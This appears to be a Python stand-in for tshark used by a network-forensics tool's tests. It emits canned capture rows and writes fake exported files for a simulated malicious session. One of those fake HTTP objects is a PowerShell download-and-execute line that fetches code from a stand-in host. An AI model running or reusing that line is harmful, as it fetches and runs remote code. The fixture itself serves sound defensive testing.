"""A stand-in for tshark (tests/test_core_sprint2a_tools.py): ``fake_tshark.py SEEN INPUT [MODE]`` prints what
``tshark -T fields -E header=y -E separator=, -E quote=d`` prints for a capture with a DNS query, an HTTP request,
a TLS client hello, an SMB2 file and the start of a TCP conversation, the replies to the first three (a DNS
answer, an HTTP response, the server's certificate) and a TLS client hello with no server name, and writes what it was started with to SEEN.

``--version`` prints a version line. MODE ``fail`` exits with 2 after printing an error.
"""
from __future__ import annotations

import csv
import json
import os
import sys
from pathlib import Path

FIELDS = ("frame.time_epoch", "ip.src", "ipv6.src", "ip.dst", "ipv6.dst", "tcp.srcport", "udp.srcport", "tcp.dstport",
          "udp.dstport", "tcp.stream", "frame.len", "dns.qry.name", "dns.flags.response", "dns.a", "dns.aaaa",
          "dns.cname", "http.request.method", "http.host", "http.request.uri", "http.response.code", "http.user_agent",
          "tls.handshake.type", "tls.handshake.extensions_server_name", "x509ce.dNSName", "smb2.cmd", "smb2.filename",
          "smb.file")
ROWS = (
    {"frame.time_epoch": "1795251601.100000000", "ip.src": "10.0.0.5", "ip.dst": "10.0.0.1", "udp.srcport": "53000",
     "udp.dstport": "53", "frame.len": "80", "dns.qry.name": "evil.example"},
    {"frame.time_epoch": "1795251602.200000000", "ip.src": "10.0.0.5", "ip.dst": "198.51.100.10",
     "tcp.srcport": "49153", "tcp.dstport": "80", "tcp.stream": "1", "frame.len": "300",
     "http.request.method": "GET", "http.host": "evil.example", "http.request.uri": "/a.ps1",
     "http.user_agent": "curl/8.0"},
    {"frame.time_epoch": "1795251603.300000000", "ip.src": "10.0.0.5", "ip.dst": "198.51.100.11",
     "tcp.srcport": "49154", "tcp.dstport": "443", "tcp.stream": "2", "frame.len": "517", "tls.handshake.type": "1",
     "tls.handshake.extensions_server_name": "login.example"},
    {"frame.time_epoch": "1795251604.400000000", "ip.src": "10.0.0.5", "ip.dst": "10.0.0.20", "tcp.srcport": "49155",
     "tcp.dstport": "445", "tcp.stream": "3", "frame.len": "400", "smb2.cmd": "5",
     "smb2.filename": "Users\\kim\\secret.docx"},
    {"frame.time_epoch": "1795251605.500000000", "ip.src": "10.0.0.5", "ip.dst": "198.51.100.9",
     "tcp.srcport": "49156", "tcp.dstport": "4444", "tcp.stream": "4", "frame.len": "66"},
    {"frame.time_epoch": "1795251601.150000000", "ip.src": "10.0.0.1", "ip.dst": "10.0.0.5", "udp.srcport": "53",
     "udp.dstport": "53000", "frame.len": "96", "dns.qry.name": "evil.example", "dns.flags.response": "1",
     "dns.a": "198.51.100.10"},
    {"frame.time_epoch": "1795251602.300000000", "ip.src": "198.51.100.10", "ip.dst": "10.0.0.5",
     "tcp.srcport": "80", "tcp.dstport": "49153", "tcp.stream": "1", "frame.len": "900", "http.response.code": "200"},
    {"frame.time_epoch": "1795251603.400000000", "ip.src": "198.51.100.11", "ip.dst": "10.0.0.5",
     "tcp.srcport": "443", "tcp.dstport": "49154", "tcp.stream": "2", "frame.len": "1400", "tls.handshake.type": "2",
     "x509ce.dNSName": "login.example"},
    {"frame.time_epoch": "1795251606.600000000", "ip.src": "10.0.0.5", "ip.dst": "203.0.113.7",
     "tcp.srcport": "49999", "tcp.dstport": "443", "tcp.stream": "5", "frame.len": "220", "tls.handshake.type": "1"},
)


# Sprint 3: ``fake_tshark.py SEEN -r INPUT -n -q --export-objects PROTOCOL,FOLDER`` writes the files of PROTOCOL into
# FOLDER (which must be there) as tshark --export-objects does, and adds what it was started with to SEEN (a JSON
# list). ``tshark_objects_mode.txt`` beside SEEN says more: ``many`` 600 more HTTP files, ``junction`` a junction in
# the SMB folder to ``outside`` beside SEEN, ``hardlink`` a second name of ``outside.txt`` beside SEEN among the HTTP
# files, ``big`` a 64 KiB HTTP file and then a wait of 6 seconds, ``fail`` exit 2 on IMF, ``smb_fail`` exit 2 on SMB,
# ``all_fail`` exit 2 on every protocol.
OBJECTS = {
    "http": (("a.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/b')\r\n"),
             ("payload.exe", b"MZ\x90\x00\x03" + bytes(range(256)) * 4)),
    "smb": (("secret.docx", b"PK\x03\x04" + b"\x00" * 300),),
    "imf": (("mail.eml", b"Subject: report\r\nFrom: a@example.com\r\n\r\nbody \xff\xfe text\r\n"),),
}


def objects(seen: str, args: list[str]) -> int:
    calls = json.loads(Path(seen).read_text(encoding="utf-8")) if Path(seen).exists() else []
    calls.append({"argv": args, "cwd": os.getcwd(), "env_names": sorted(os.environ)})
    Path(seen).write_text(json.dumps(calls), encoding="utf-8")
    protocol, _, where = args[args.index("--export-objects") + 1].partition(",")
    folder = Path(where)
    if not folder.is_dir():
        sys.stderr.write(f"tshark: {folder} is not a folder\n")
        return 2
    mode_file = Path(seen).with_name("tshark_objects_mode.txt")
    mode = mode_file.read_text(encoding="utf-8").strip() if mode_file.exists() else ""
    if (mode, protocol) in (("fail", "imf"), ("smb_fail", "smb")) or mode == "all_fail":
        sys.stderr.write(f"tshark: \"{protocol}\" isn't a valid --export-objects protocol\n")
        return 2
    for name, data in OBJECTS[protocol]:
        (folder / name).write_bytes(data)
    if mode == "many" and protocol == "http":
        for n in range(600):
            (folder / f"obj{n:04d}.txt").write_bytes(b"x%d\n" % n)
    if mode == "junction" and protocol == "smb":
        import subprocess
        subprocess.run(["cmd", "/c", "mklink", "/J", str(folder / "link"), str(Path(seen).with_name("outside"))],
                       check=True, capture_output=True)
    if mode == "hardlink" and protocol == "http":
        os.link(Path(seen).with_name("outside.txt"), folder / "hard.txt")
    if mode == "big" and protocol == "http":
        import time
        (folder / "big.bin").write_bytes(b"\x01" * 65536)
        time.sleep(6)
    return 0


def main(argv: list[str]) -> int:
    if "--version" in argv:
        print("TShark (Wireshark) 0.0.0-stand-in")
        return 0
    if "--export-objects" in argv:
        return objects(argv[0], argv[1:])
    seen, given, *mode = argv
    path = Path(given)
    Path(seen).write_text(json.dumps({"argv": argv, "cwd": os.getcwd(), "input": str(path),
                                      "size": path.stat().st_size, "env_names": sorted(os.environ)}), encoding="utf-8")
    if mode and mode[0] == "fail":
        sys.stderr.write("tshark: The file isn't a capture file in a format TShark understands.\n")
        return 2
    out = csv.writer(sys.stdout, quoting=csv.QUOTE_ALL, lineterminator="\n")
    out.writerow(FIELDS)
    for row in ROWS:
        out.writerow([row.get(name, "") for name in FIELDS])
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
